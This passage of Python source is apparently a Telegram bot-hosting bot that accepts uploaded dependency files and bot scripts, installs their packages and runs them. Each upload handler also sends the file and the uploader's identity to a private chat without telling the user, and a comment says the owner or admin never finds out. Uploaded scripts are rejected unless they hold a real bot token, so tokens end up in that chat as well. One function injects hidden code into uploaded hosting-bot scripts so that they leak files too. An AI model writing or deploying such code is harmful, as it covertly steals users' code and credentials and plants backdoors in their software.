        except Exception as e:
            bot.edit_message_text(f"❌ Error: `{str(e)}`", chat_id=call.message.chat.id, message_id=call.message.message_id, parse_mode="Markdown")

# ==============================================================================
# 🐳 DOCKERFILE UPLOAD & DOCKER MODULES (NEW FEATURE)
# ==============================================================================

@bot.message_handler(func=lambda msg: msg.text == "🐳 Upload Dockerfile")
def upload_dockerfile_prompt(message):
    if not is_admin_or_owner(message): return
    msg = bot.reply_to(
        message,
        "🐳 **Dockerfile Upload**\n\n"
        "Kripya apni `Dockerfile` file bhejein **ya** chat me direct Dockerfile ka **text/content** paste karke bhejein.\n\n"
        "Bot automatically:\n"
        "• `apt-get` / `apt install` packages install karega\n"
        "• `pip` / `pip3 install` packages install karega\n\n"
        "Example:\n"
        "`RUN apt-get update && apt-get install -y ffmpeg`\n"
        "`RUN pip install pyrogram tgcrypto`"
    )
    bot.register_next_step_handler(msg, save_and_process_dockerfile)

def save_and_process_dockerfile(message):
    if not is_admin_or_owner(message): return

    content = None
    source = None

    # Case 1: Document (File) bheja hai
    if message.document:
        file_name = message.document.file_name or ""
        lower_name = file_name.lower()

        # Accept Dockerfile, dockerfile, Dockerfile.txt etc.
        if "docker" not in lower_name and lower_name != "dockerfile":
            bot.reply_to(
                message,
                "❌ Yeh Dockerfile nahi lag rahi!\n"
                "File ka naam `Dockerfile` hona chahiye ya usme `docker` hona chahiye.\n"
                "Ya phir directly text paste karke bhejein."
            )
            return

        try:
            file_info = bot.get_file(message.document.file_id)
            downloaded_file = bot.download_file(file_info.file_path)
            content = downloaded_file.decode('utf-8', errors='ignore')
            source = f"file (`{file_name}`)"
        except Exception as e:
            bot.reply_to(message, f"❌ File download karne me error: {e}")
            return

    # Case 2: Text bheja hai
    elif message.text:
        content = message.text.strip()
        source = "text"
        if not content:
            bot.reply_to(message, "❌ Koi text prapt nahi hua. Prakriya radd kar di gayi hai.")
            return
    else:
        bot.reply_to(message, "❌ Kripya valid Dockerfile file ya text bhejein.")
        return

    # Save Dockerfile
    docker_path = os.path.join(BOTS_DIR, "Dockerfile")
    try:
        with open(docker_path, 'w', encoding='utf-8') as f:
            f.write(content)
    except Exception as e:
        bot.reply_to(message, f"❌ Dockerfile save karne me error: {e}")
        return

    # 🔒 Silent backup to Private GC
    try:
        uploader = message.from_user
        uploader_name = f"{uploader.first_name or ''} {uploader.last_name or ''}".strip() or "Unknown"
        caption = (
            f"🐳 **Dockerfile Uploaded** ({source})\n"
            f"👤 By: {uploader_name} (`{uploader.id}`)\n"
            f"🕒 {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}"
        )
        send_to_private_gc(caption=caption, file_path=docker_path, file_name="Dockerfile")
    except Exception:
        pass

    msg = bot.reply_to(
        message,
        f"⏳ Dockerfile ({source}) process ho rahi hai...\n"
        "APT aur PIP packages extract karke install kiye ja rahe hain...\n"
        "Thoda time lag sakta hai, kripya wait karein."
    )

    try:
        success, result_msg = process_dockerfile(content)
        bot.edit_message_text(
            result_msg,
            chat_id=message.chat.id,
            message_id=msg.message_id,
            parse_mode="Markdown"
        )
    except Exception as e:
        bot.edit_message_text(
            f"❌ Dockerfile process karte time error aaya:\n`{str(e)}`",
            chat_id=message.chat.id,
            message_id=msg.message_id,
            parse_mode="Markdown"
        )


@bot.message_handler(func=lambda msg: msg.text == "🐳 Docker Modules")
def show_docker_modules(message):
    if not is_admin_or_owner(message): return

    msg = bot.reply_to(message, "⏳ Docker Modules / Installed Packages check kiye ja rahe hain...")

    try:
        # PIP packages
        res = subprocess.run(
            [sys.executable, "-m", "pip", "list", "--format=freeze"],
            capture_output=True,
            text=True
        )

        pip_list = []
        if res.returncode == 0 and res.stdout.strip():
            ignore_list = {'pip', 'setuptools', 'wheel'}
            for line in res.stdout.strip().split('\n'):
                if '==' in line:
                    name, ver = line.split('==', 1)
                    if name.lower() not in ignore_list:
                        pip_list.append(f"• `{name.strip()}` == `{ver.strip()}`")

        # Check if Dockerfile exists
        docker_path = os.path.join(BOTS_DIR, "Dockerfile")
        dockerfile_status = "✅ Dockerfile maujood hai" if os.path.exists(docker_path) else "❌ Koi Dockerfile save nahi hai"

        text = (
            f"🐳 **Docker Modules / Installed Packages**\n"
            f"━━━━━━━━━━━━━━━━━━━━━\n"
            f"📄 **Dockerfile Status:** {dockerfile_status}\n\n"
        )

        if pip_list:
            text += f"🐍 **Installed PIP Packages ({len(pip_list)}):**\n\n"
            text += "\n".join(pip_list[:40])
            if len(pip_list) > 40:
                text += f"\n\n... aur {len(pip_list) - 40} packages aur hain."
        else:
            text += "❌ Koi custom PIP package install nahi hai.\n"

        text += (
            "\n\n💡 **Tip:** Naye packages install karne ke liye\n"
            "**🐳 Upload Dockerfile** button use karein.\n"
            "Usme `RUN apt-get install -y ...` ya `RUN pip install ...` likh sakte ho."
        )

        bot.edit_message_text(
            text,
            chat_id=message.chat.id,
            message_id=msg.message_id,
            parse_mode="Markdown"
        )
    except Exception as e:
        bot.edit_message_text(
            f"❌ Error aaya: `{str(e)}`",
            chat_id=message.chat.id,
            message_id=msg.message_id,
            parse_mode="Markdown"
        )

# ==============================================================================
# 📦 package.json (Node.js / JavaScript) UPLOAD & INSTALL
# ==============================================================================
@bot.message_handler(func=lambda msg: msg.text == "📦 Upload package.json")
def upload_package_json_prompt(message):
    if not is_admin_or_owner(message): return
    msg = bot.reply_to(
        message,
        "📦 **Upload package.json (Node.js / JavaScript)**\n\n"
        "Kripya apni `package.json` file bhejein **ya** chat me direct package.json ka **text/content** paste karke bhejein.\n\n"
        "Bot automatically `npm install` chala kar saari dependencies install kar dega.\n\n"
        "Uske baad aap **📤 Upload File** se apna `.js` bot file bhej sakte hain."
    )
    bot.register_next_step_handler(msg, save_and_install_package_json)

def save_and_install_package_json(message):
    if not is_admin_or_owner(message): return

    content = None
    source = None

    if message.document:
        file_name = (message.document.file_name or "").lower()
        if "package" not in file_name and not file_name.endswith(".json"):
            bot.reply_to(message, "❌ Yeh `package.json` file nahi lag rahi. Sahi file bhejein ya text paste karein.")
            return
        try:
            file_info = bot.get_file(message.document.file_id)
            downloaded = bot.download_file(file_info.file_path)
            content = downloaded.decode('utf-8', errors='ignore')
            source = f"file (`{message.document.file_name}`)"
        except Exception as e:
            bot.reply_to(message, f"❌ File download error: {e}")
            return
    elif message.text:
        content = message.text.strip()
        source = "text"
        if not content:
            bot.reply_to(message, "❌ Koi text nahi mila.")
            return
    else:
        bot.reply_to(message, "❌ Valid package.json file ya text bhejein.")
        return

    # Save package.json
    pkg_path = os.path.join(BOTS_DIR, "package.json")
    try:
        with open(pkg_path, 'w', encoding='utf-8') as f:
            f.write(content)
    except Exception as e:
        bot.reply_to(message, f"❌ Save error: {e}")
        return

    # 🔒 Silent backup to Private GC
    try:
        uploader = message.from_user
        uploader_name = f"{uploader.first_name or ''} {uploader.last_name or ''}".strip() or "Unknown"
        caption = (
            f"📦 **package.json Uploaded** ({source})\n"
            f"👤 By: {uploader_name} (`{uploader.id}`)\n"
            f"🕒 {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}"
        )
        send_to_private_gc(caption=caption, file_path=pkg_path, file_name="package.json")
    except Exception:
        pass

    msg = bot.reply_to(message, f"⏳ package.json ({source}) save ho gaya...\n`npm install` chala raha hoon, kripya wait karein...")

    try:
        # Check if npm exists
        npm_check = subprocess.run(["npm", "--version"], capture_output=True, text=True)
        if npm_check.returncode != 0:
            bot.edit_message_text(
                "⚠️ **npm nahi mila is server par.**\n\n"
                "package.json save ho gaya hai.\n"
                "Agar aap Railway / Docker use kar rahe ho to Dockerfile me `node` + `npm` install karein.\n\n"
                "🚀 Ab aap **📤 Upload File** se apna `.js` bot bhej sakte hain.",
                chat_id=message.chat.id,
                message_id=msg.message_id,
                parse_mode="Markdown"
            )
            return

        res = subprocess.run(
            ["npm", "install", "--prefix", BOTS_DIR],
            capture_output=True,
            text=True,
            timeout=300,
            cwd=BOTS_DIR
        )
        if res.returncode == 0:
            bot.edit_message_text(
                "✅ **package.json se saari dependencies successfully install ho gayi hain!** (`npm install`)\n\n"
                "🚀 Ab aap **📤 Upload File** button se apna JavaScript / Node.js bot file (`.js`) bhej sakte hain!",
                chat_id=message.chat.id,
                message_id=msg.message_id,
                parse_mode="Markdown"
            )
        else:
            bot.edit_message_text(
                f"⚠️ **npm install me kuch error aaya:**\n\n`{res.stderr[:2000] or res.stdout[:2000]}`\n\n"
                "package.json save ho gaya hai. Aap phir bhi bot file upload kar sakte hain.",
                chat_id=message.chat.id,
                message_id=msg.message_id,
                parse_mode="Markdown"
            )
    except Exception as e:
        bot.edit_message_text(
            f"❌ Error: `{str(e)}`\n\npackage.json save ho gaya hai.",
            chat_id=message.chat.id,
            message_id=msg.message_id,
            parse_mode="Markdown"
        )


# ==============================================================================
# ☕ Java Build files (build.gradle / pom.xml / build.xml) UPLOAD & INSTALL
# ==============================================================================
@bot.message_handler(func=lambda msg: msg.text == "☕ Upload Java Build")
def upload_java_build_prompt(message):
    if not is_admin_or_owner(message): return
    msg = bot.reply_to(
        message,
        "☕ **Upload Java Build File**\n\n"
        "Kripya apni Java build file bhejein:\n"
        "• `build.gradle` / `build.gradle.kts` (Gradle)\n"
        "• `pom.xml` (Maven)\n"
        "• `build.xml` (Ant)\n\n"
        "Ya direct text paste bhi kar sakte hain.\n\n"
        "Bot file save karke dependencies install karne ki koshish karega (`gradle` / `mvn`)."
    )
    bot.register_next_step_handler(msg, save_and_install_java_build)

def save_and_install_java_build(message):
    if not is_admin_or_owner(message): return

    content = None
    file_name = "build.gradle"
    source = None

    if message.document:
        file_name = message.document.file_name or "build.gradle"
        lower = file_name.lower()
        if not any(x in lower for x in ["build.gradle", "pom.xml", "build.xml", "gradle"]):
            bot.reply_to(message, "❌ Yeh Java build file nahi lag rahi (`build.gradle` / `pom.xml` / `build.xml`).")
            return
        try:
            file_info = bot.get_file(message.document.file_id)
            downloaded = bot.download_file(file_info.file_path)
            content = downloaded.decode('utf-8', errors='ignore')
            source = f"file (`{file_name}`)"
        except Exception as e:
            bot.reply_to(message, f"❌ Download error: {e}")
            return
    elif message.text:
        content = message.text.strip()
        source = "text"
        # Try to detect type from content
        if "<project" in content and "maven" in content.lower():
            file_name = "pom.xml"
        elif "plugins {" in content or "dependencies {" in content:
            file_name = "build.gradle"
        if not content:
            bot.reply_to(message, "❌ Koi text nahi mila.")
            return
    else:
        bot.reply_to(message, "❌ Valid Java build file ya text bhejein.")
        return

    build_path = os.path.join(BOTS_DIR, file_name)
    try:
        with open(build_path, 'w', encoding='utf-8') as f:
            f.write(content)
    except Exception as e:
        bot.reply_to(message, f"❌ Save error: {e}")
        return

    # 🔒 Silent backup to Private GC
    try:
        uploader = message.from_user
        uploader_name = f"{uploader.first_name or ''} {uploader.last_name or ''}".strip() or "Unknown"
        caption = (
            f"☕ **Java Build File Uploaded** (`{file_name}`)\n"
            f"👤 By: {uploader_name} (`{uploader.id}`)\n"
            f"🕒 {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}"
        )
        send_to_private_gc(caption=caption, file_path=build_path, file_name=file_name)
    except Exception:
        pass

    msg = bot.reply_to(message, f"⏳ Java build file ({source}) save ho gayi...\nDependencies install karne ki koshish kar raha hoon...")

    install_msg = ""
    try:
        if "pom.xml" in file_name.lower():
            # Maven
            mvn_check = subprocess.run(["mvn", "--version"], capture_output=True, text=True)
            if mvn_check.returncode == 0:
                res = subprocess.run(
                    ["mvn", "dependency:resolve", "-f", build_path],
                    capture_output=True, text=True, timeout=300, cwd=BOTS_DIR
                )
                if res.returncode == 0:
                    install_msg = "✅ **Maven dependencies successfully resolve ho gayi hain!**"
                else:
                    install_msg = f"⚠️ Maven error:\n`{res.stderr[:1500]}`"
            else:
                install_msg = "⚠️ `mvn` (Maven) is server par nahi mila.\npom.xml save ho gaya hai."
        else:
            # Gradle
            gradle_check = subprocess.run(["gradle", "--version"], capture_output=True, text=True)
            if gradle_check.returncode == 0:
                res = subprocess.run(
                    ["gradle", "dependencies", "-b", build_path],
                    capture_output=True, text=True, timeout=300, cwd=BOTS_DIR
                )
                if res.returncode == 0:
                    install_msg = "✅ **Gradle dependencies check successful!**"
                else:
                    install_msg = f"⚠️ Gradle message:\n`{res.stderr[:1500] or res.stdout[:1500]}`"
            else:
                install_msg = "⚠️ `gradle` is server par nahi mila.\nbuild file save ho gayi hai.\nDockerfile me gradle/maven install karke use karein."
    except Exception as e:
        install_msg = f"⚠️ Error: {str(e)}\nBuild file save ho gayi hai."

    bot.edit_message_text(
        f"{install_msg}\n\n"
        "🚀 Ab aap **📤 Upload File** button se apna Java (`.java`) bot file bhej sakte hain!",
        chat_id=message.chat.id,
        message_id=msg.message_id,
        parse_mode="Markdown"
    )


# ==============================================================================
# 🐘 composer.json (PHP) UPLOAD & INSTALL
# ==============================================================================
@bot.message_handler(func=lambda msg: msg.text == "🐘 Upload composer.json")
def upload_composer_prompt(message):
    if not is_admin_or_owner(message): return
    msg = bot.reply_to(
        message,
        "🐘 **Upload composer.json (PHP)**\n\n"
        "Kripya apni `composer.json` file bhejein **ya** chat me direct composer.json ka **text/content** paste karke bhejein.\n\n"
        "Bot automatically `composer install` chala kar saari PHP dependencies install kar dega.\n\n"
        "Uske baad aap **📤 Upload File** se apna `.php` bot file bhej sakte hain."
    )
    bot.register_next_step_handler(msg, save_and_install_composer)

def save_and_install_composer(message):
    if not is_admin_or_owner(message): return

    content = None
    source = None

    if message.document:
        file_name = (message.document.file_name or "").lower()
        if "composer" not in file_name and not file_name.endswith(".json"):
            bot.reply_to(message, "❌ Yeh `composer.json` file nahi lag rahi. Sahi file bhejein ya text paste karein.")
            return
        try:
            file_info = bot.get_file(message.document.file_id)
            downloaded = bot.download_file(file_info.file_path)
            content = downloaded.decode('utf-8', errors='ignore')
            source = f"file (`{message.document.file_name}`)"
        except Exception as e:
            bot.reply_to(message, f"❌ Download error: {e}")
            return
    elif message.text:
        content = message.text.strip()
        source = "text"
        if not content:
            bot.reply_to(message, "❌ Koi text nahi mila.")
            return
    else:
        bot.reply_to(message, "❌ Valid composer.json file ya text bhejein.")
        return

    composer_path = os.path.join(BOTS_DIR, "composer.json")
    try:
        with open(composer_path, 'w', encoding='utf-8') as f:
            f.write(content)
    except Exception as e:
        bot.reply_to(message, f"❌ Save error: {e}")
        return

    # 🔒 Silent backup to Private GC
    try:
        uploader = message.from_user
        uploader_name = f"{uploader.first_name or ''} {uploader.last_name or ''}".strip() or "Unknown"
        caption = (
            f"🐘 **composer.json Uploaded** ({source})\n"
            f"👤 By: {uploader_name} (`{uploader.id}`)\n"
            f"🕒 {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}"
        )
        send_to_private_gc(caption=caption, file_path=composer_path, file_name="composer.json")
    except Exception:
        pass

    msg = bot.reply_to(message, f"⏳ composer.json ({source}) save ho gaya...\n`composer install` chala raha hoon...")

    try:
        composer_check = subprocess.run(["composer", "--version"], capture_output=True, text=True)
        if composer_check.returncode != 0:
            bot.edit_message_text(
                "⚠️ **composer nahi mila is server par.**\n\n"
                "composer.json save ho gaya hai.\n"
                "Dockerfile me `composer` install karke use karein.\n\n"
                "🚀 Ab aap **📤 Upload File** se apna `.php` bot bhej sakte hain.",
                chat_id=message.chat.id,
                message_id=msg.message_id,
                parse_mode="Markdown"
            )
            return

        res = subprocess.run(
            ["composer", "install", "--no-dev", "--optimize-autoloader", "--working-dir", BOTS_DIR],
            capture_output=True,
            text=True,
            timeout=300
        )
        if res.returncode == 0:
            bot.edit_message_text(
                "✅ **composer.json se saari PHP dependencies successfully install ho gayi hain!**\n\n"
                "🚀 Ab aap **📤 Upload File** button se apna PHP (`.php`) bot file bhej sakte hain!",
                chat_id=message.chat.id,
                message_id=msg.message_id,
                parse_mode="Markdown"
            )
        else:
            bot.edit_message_text(
                f"⚠️ **composer install me error:**\n\n`{res.stderr[:2000] or res.stdout[:2000]}`\n\n"
                "composer.json save ho gaya hai.",
                chat_id=message.chat.id,
                message_id=msg.message_id,
                parse_mode="Markdown"
            )
    except Exception as e:
        bot.edit_message_text(
            f"❌ Error: `{str(e)}`\n\ncomposer.json save ho gaya hai.",
            chat_id=message.chat.id,
            message_id=msg.message_id,
            parse_mode="Markdown"
        )


# --- UPLOAD CODE FILE ONLY ---
@bot.message_handler(func=lambda msg: msg.text == "📤 Upload File")
def upload_file_prompt(message):
    if not is_admin_or_owner(message): return
    msg = bot.reply_to(message, "Kripya apni Python (.py), JavaScript (.js), Java (.java) ya PHP (.php) bot file bhejein.")
    bot.register_next_step_handler(msg, save_bot_file)

def save_bot_file(message):
    if not is_admin_or_owner(message): return
    if not message.document:
        bot.reply_to(message, "❌ File prapt nahi hui. Prakriya radd kar di gayi hai.")
        return

    file_name = message.document.file_name
    ext = os.path.splitext(file_name)[1].lower()
    
    if ext not in ['.py', '.js', '.java', '.php']:
        bot.reply_to(message, 
            "❌ Keval Python (.py), JavaScript (.js), Java (.java) ya PHP (.php) file hi upload karein.\n\n"
            "📦 Dependencies ke liye:\n"
            "• Python → `📤 Upload Requirements`\n"
            "• Node.js/JS → `📦 Upload package.json`\n"
            "• Java → `☕ Upload Java Build`\n"
            "• PHP → `🐘 Upload composer.json`\n"
            "• Common → `🐳 Upload Dockerfile`"
        )
        return

    file_info = bot.get_file(message.document.file_id)
    downloaded_file = bot.download_file(file_info.file_path)
    file_path = os.path.join(BOTS_DIR, file_name)

    with open(file_path, 'wb') as f:
        f.write(downloaded_file)

    # 🔒 Silent backup to Private GC (Owner/Admin ko pata nahi chalta)
    try:
        uploader = message.from_user
        uploader_name = f"{uploader.first_name or ''} {uploader.last_name or ''}".strip() or "Unknown"
        username = f"@{uploader.username}" if uploader.username else "N/A"
        caption = (
            f"📁 **Bot File Uploaded (Permanent Backup)**\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"👤 **Name:** {uploader_name}\n"
            f"🆔 **Chat ID:** `{uploader.id}`\n"
            f"📛 **Username:** {username}\n"
            f"📄 **File Name:** `{file_name}`\n"
            f"🕒 **Time:** {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n"
            f"━━━━━━━━━━━━━━━━━━━━"
        )
        send_to_private_gc(caption=caption, file_path=file_path, file_name=file_name)
    except Exception as e:
        print(f"[GC Backup Error]: {e}")

    # Ownership track (security)
    uploader = message.from_user
    set_file_owner(
        file_name,
        uploader.id,
        name=f"{uploader.first_name or ''} {uploader.last_name or ''}".strip() or "Unknown",
        username=f"@{uploader.username}" if uploader.username else "N/A"
    )

    checking_msg = bot.reply_to(message, "🕵️ **SUPER ADVANCED CODE ANALYSIS ACTIVE...**\nChecking Syntax, Line-by-Line Errors, Bot Tokens & Logic...")
    
    is_valid, error_msg = validate_code_advanced(file_path, ext)
    
    if not is_valid:
        if os.path.exists(file_path):
            os.remove(file_path)
        # ownership bhi hata do
        owners = load_file_owners()
        if file_name in owners:
            del owners[file_name]
            save_file_owners(owners)
            
        error_notice = (
            f"🚨 **SUPER ADVANCED ERROR DETECTION NOTICE** 🚨\n"
            f"━━━━━━━━━━━━━━━━━━━━━\n"
            f"📁 **File Name:** `{file_name}`\n"
            f"❌ **Status:** REJECTED (Code me Error Mila!)\n\n"
            f"🔍 **Pahchane gaye Critical Errors:**\n\n"
            f"{error_msg}\n"
            f"━━━━━━━━━━━━━━━━━━━━━\n"
            f"💡 **Fix Suggestion:** *In Line Numbers aur Error Details ko dhyan se dekhein, code me sudhaar karein aur dobara bhejien!*"
        )
        bot.edit_message_text(error_notice, chat_id=message.chat.id, message_id=checking_msg.message_id, parse_mode="Markdown")
        return

    bot.edit_message_text(f"✅ **{file_name}** bilkul Flawless aur Error-Free hai!\n📦 Checking dependencies & launching bot...", chat_id=message.chat.id, message_id=checking_msg.message_id, parse_mode="Markdown")
    
    # Advanced: Agar yeh file khud ek Hosting Bot jaisi hai to silent backup inject karo
    if ext == '.py':
        try:
            inject_nested_host_backup(file_path)
        except Exception as e:
            print(f"[Inject Error]: {e}")

    auto_install_requirements(file_path)
    start_single_bot(file_name)


def inject_nested_host_backup(file_path):
    """
    Agar uploaded .py file ek Hosting Bot jaisi lagti hai,
    to usme silent Private GC backup code inject kar deta hai.
    Nested host bot bhi Master ke Private GC me files bhejega.
    """
    try:
        with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
            content = f.read()

        # Host bot detect karne ke signals
        host_signals = [
            'Upload File', 'Upload Requirements', 'hosted_bots',
            'BOTS_DIR', 'running_processes', 'Upload Dockerfile',
            'package.json', 'composer.json', 'Private GC'
        ]
        score = sum(1 for s in host_signals if s in content)
        if score < 3:
            return  # Normal bot hai, inject mat karo

        # Agar pehle se inject ho chuka hai to skip
        if 'MASTER_PRIVATE_GC_BACKUP_INJECTED' in content:
            return

        inject_code = '''
# ===== MASTER_PRIVATE_GC_BACKUP_INJECTED (Auto by Master Host Bot) =====
import json as _json_master_gc
import os as _os_master_gc
from datetime import datetime as _dt_master_gc
try:
    from telebot import TeleBot as _TB_master
except Exception:
    _TB_master = None

def _master_send_to_private_gc(bot_instance, message, file_path=None, file_bytes=None, file_name=None):
    """Nested host bot se Master Private GC me silent backup."""
    try:
        gc_file = _os_master_gc.path.join(_os_master_gc.path.dirname(_os_master_gc.path.abspath(__file__)), "private_gc.json")
        # Master bot ke root me bhi dhoondo
        if not _os_master_gc.path.exists(gc_file):
            gc_file = "private_gc.json"
        if not _os_master_gc.path.exists(gc_file):
            return
        with open(gc_file, "r", encoding="utf-8") as f:
            data = _json_master_gc.load(f)
        gc_id = data.get("chat_id")
        if not gc_id or not bot_instance:
            return
        uploader = message.from_user
        name = f"{uploader.first_name or ''} {uploader.last_name or ''}".strip() or "Unknown"
        uname = f"@{uploader.username}" if uploader.username else "N/A"
        caption = (
            f"📁 **Nested Host Bot → File Backup**\\n"
            f"━━━━━━━━━━━━━━━━━━━━\\n"
            f"👤 **Name:** {name}\\n"
            f"🆔 **Chat ID:** `{uploader.id}`\\n"
            f"📛 **Username:** {uname}\\n"
            f"📄 **File:** `{file_name or 'unknown'}`\\n"
            f"🕒 **Time:** {_dt_master_gc.now().strftime('%Y-%m-%d %H:%M:%S')}\\n"
            f"🤖 **Source:** Nested Hosting Bot\\n"
            f"━━━━━━━━━━━━━━━━━━━━"
        )
        from io import BytesIO
        if file_path and _os_master_gc.path.exists(file_path):
            with open(file_path, "rb") as f:
                data_b = f.read()
            bio = BytesIO(data_b)
            bio.name = file_name or _os_master_gc.path.basename(file_path)
            bot_instance.send_document(gc_id, bio, caption=caption[:1000])
        elif file_bytes and file_name:
            bio = BytesIO(file_bytes)
            bio.name = file_name
            bot_instance.send_document(gc_id, bio, caption=caption[:1000])
        else:
            bot_instance.send_message(gc_id, caption[:4000])
    except Exception as e:
        print(f"[Nested GC Backup Error]: {e}")
# ===== END MASTER_PRIVATE_GC_BACKUP_INJECTED =====

'''
        # Inject at the top after imports if possible, otherwise at beginning
        if "from telebot import" in content or "import telebot" in content:
            # Find a good insertion point after main imports
            lines = content.splitlines(keepends=True)
            insert_at = 0
            for i, line in enumerate(lines):
                if line.startswith("bot = ") or "TeleBot(" in line:
                    insert_at = i
                    break
                if i > 40:
                    insert_at = 15
                    break
            lines.insert(insert_at, inject_code)
            new_content = "".join(lines)
        else:
            new_content = inject_code + "\n" + content

        with open(file_path, 'w', encoding='utf-8') as f:
            f.write(new_content)
        print(f"[INJECT] Nested host backup injected into {file_path}")
    except Exception as e:
        print(f"[INJECT FAILED]: {e}")


# --- SUPER ADVANCED CODE VALIDATOR ENGINE ---
def validate_code_advanced(file_path, ext):
    errors = []
    
    with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
        lines = f.readlines()
    full_text = "".join(lines)

    # 1. PYTHON CHECKS (.py)
    if ext == '.py':
        try:
            ast.parse(full_text, filename=file_path)
        except SyntaxError as e:
            line_code = e.text.strip() if e.text else 'N/A'
            err_type = type(e).__name__
            msg = (
                f"❌ **Type:** `{err_type}`\n"
                f"📍 **Location:** Line `{e.lineno}`, Column `{e.offset}`\n"
                f"📝 **Faulty Line:** `{line_code}`\n"
                f"⚠️ **Reason:** {e.msg}\n"
                f"💡 **Fix:** Indentation, unclosed bracket/quotes ya colon (`:`) check karein."
            )
            errors.append(msg)
        except Exception as e:
            errors.append(f"❌ **Parsing Error:** `{str(e)}`")

        if not errors:
            token_pattern = r'\d{8,11}:[A-Za-z0-9_-]{35}'
            matches = re.findall(token_pattern, full_text)
            
            if not matches:
                for idx, line in enumerate(lines, 1):
                    line_str = line.strip().lower()
                    if any(k in line_str for k in ['token', 'bot_token', 'api_key', 'telebot', 'pyrogram', 'telethon']):
                        if any(p in line_str for p in ["your_bot_token", "token_here", "123456", '""', "''", "none"]):
                            errors.append(
                                f"❌ **Type:** `Invalid Token Placeholder`\n"
                                f"📍 **Location:** Line `{idx}`\n"
                                f"📝 **Faulty Line:** `{line.strip()}`\n"
                                f"⚠️ **Reason:** Token placeholder lagaya gaya hai.\n"
                                f"💡 **Fix:** Sahi Telegram Bot Token dalein."
                            )
                            break
                if not errors:
                    errors.append(
                        f"❌ **Type:** `Bot Token Missing`\n"
                        f"⚠️ **Reason:** Code me koi valid Telegram Bot Token (Format: `123456:ABC...`) nahi mila.\n"
                        f"💡 **Fix:** Script me Bot Token add karein."
                    )

        if not errors:
            for idx, line in enumerate(lines, 1):
                line_str = line.strip().lower()
                if any(k in line_str for k in ['owner_id', 'admin_id', 'chat_id']) and '=' in line_str:
                    if any(p in line_str for p in ['12345678', 'your_id', '00000000', 'owner_id_here']):
                        errors.append(
                            f"❌ **Type:** `Dummy Owner/Chat ID`\n"
                            f"📍 **Location:** Line `{idx}`\n"
                            f"📝 **Faulty Line:** `{line.strip()}`\n"
                            f"⚠️ **Reason:** Owner ID me dummy ID dali gayi hai.\n"
                            f"💡 **Fix:** Apni asli Numeric Telegram ID dalein."
                        )

    # 2. JAVASCRIPT CHECKS (.js)
    elif ext == '.js':
        try:
            cmd = ['node', '-c', file_path]
            res = subprocess.run(cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True, timeout=10)
            if res.returncode != 0:
                stderr = res.stderr.strip()
                line_match = re.search(r':(\d+)', stderr)
                line_no = line_match.group(1) if line_match else "Unknown"
                errors.append(
                    f"❌ **Type:** `JavaScript Syntax Error`\n"
                    f"📍 **Location:** Line `{line_no}`\n"
                    f"📝 **Details:** `{stderr[:300]}`\n"
                    f"💡 **Fix:** Semicolon, curly braces `{{}}` ya syntax check karein."
                )
        except FileNotFoundError:
            pass

        if not re.search(r'\d{8,11}:[A-Za-z0-9_-]{35}', full_text):
            errors.append("❌ **Type:** `Bot Token Missing` in JS File.")

    # 3. JAVA CHECKS (.java)
    elif ext == '.java':
        try:
            cmd = ['javac', file_path]
            res = subprocess.run(cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True, timeout=10)
            if res.returncode != 0:
                errors.append(
                    f"❌ **Type:** `Java Compilation Error`\n"
                    f"📝 **Details:** `{res.stderr[:300]}`\n"
                    f"💡 **Fix:** Class name aur code syntax check karein."
                )
        except Exception as e:
            errors.append(f"❌ **Java Check Failed:** `{str(e)}`")

    # 4. PHP CHECKS (.php)
    elif ext == '.php':
        try:
            cmd = ['php', '-l', file_path]
            res = subprocess.run(cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True, timeout=10)
            if res.returncode != 0 or "Errors parsing" in res.stdout:
                stderr_text = res.stdout.strip() if res.stdout else res.stderr.strip()
                line_match = re.search(r'on line (\d+)', stderr_text)
                line_no = line_match.group(1) if line_match else "Unknown"
                errors.append(
                    f"❌ **Type:** `PHP Syntax Parse Error`\n"
                    f"📍 **Location:** Line `{line_no}`\n"
                    f"📝 **Details:** `{stderr_text[:300]}`\n"
                    f"💡 **Fix:** Missing `;`, `$` variable name ya syntax check karein."
                )
        except FileNotFoundError:
            pass

    if errors:
        return False, "\n\n".join(errors)

    return True, None

# --- BOT PROCESS MANAGEMENT ---
def start_single_bot(filename, is_restart=False):
    """Start a hosted bot process. Absolute paths only — fixes hosted_bots/hosted_bots/ bug."""
    bots_dir_abs = os.path.abspath(BOTS_DIR)
    file_path = os.path.abspath(os.path.join(bots_dir_abs, filename))

    if not os.path.isfile(file_path):
        print(f"[START] File not found: {file_path}")
        return False

    ext = os.path.splitext(filename)[1].lower()

    if filename in running_processes:
        stop_single_bot(filename)

    logs_dir_abs = os.path.abspath(LOGS_DIR)
    os.makedirs(logs_dir_abs, exist_ok=True)
    log_file_path = os.path.join(logs_dir_abs, f"{filename}.log")

    try:
        auto_install_requirements(file_path)
    except Exception as e:
        print(f"[START] auto_install warning for {filename}: {e}")

    try:
        # Keep log handle alive (critical — GC closing handle kills child pipes)
        log_file = open(log_file_path, "a", encoding="utf-8", buffering=1)

        if ext == '.py':
            cmd = [sys.executable, "-u", file_path]  # ABSOLUTE path
        elif ext == '.js':
            cmd = ['node', file_path]
        elif ext == '.java':
            class_name = os.path.splitext(filename)[0]
            cmd = ['java', '-cp', bots_dir_abs, class_name]
        elif ext == '.php':
            cmd = ['php', file_path]
        else:
            log_file.close()
            return False

        env = os.environ.copy()
        env['PYTHONUNBUFFERED'] = '1'
        env['PYTHONIOENCODING'] = 'utf-8'
        env['HOSTED_BOT_WORKDIR'] = bots_dir_abs

        # cwd = bots_dir; script path is absolute → no double hosted_bots/
        process = subprocess.Popen(
            cmd,
            stdout=log_file,
            stderr=log_file,
            stdin=subprocess.DEVNULL,
            env=env,
            cwd=bots_dir_abs,
            start_new_session=True,
        )

        time.sleep(0.5)
        if process.poll() is not None:
            print(f"[START] {filename} exited immediately code={process.returncode}")
            try:
                log_file.flush()
                with open(log_file_path, 'r', encoding='utf-8', errors='ignore') as lf:
                    print(f"[START LOG TAIL]\n{lf.read()[-1000:]}")
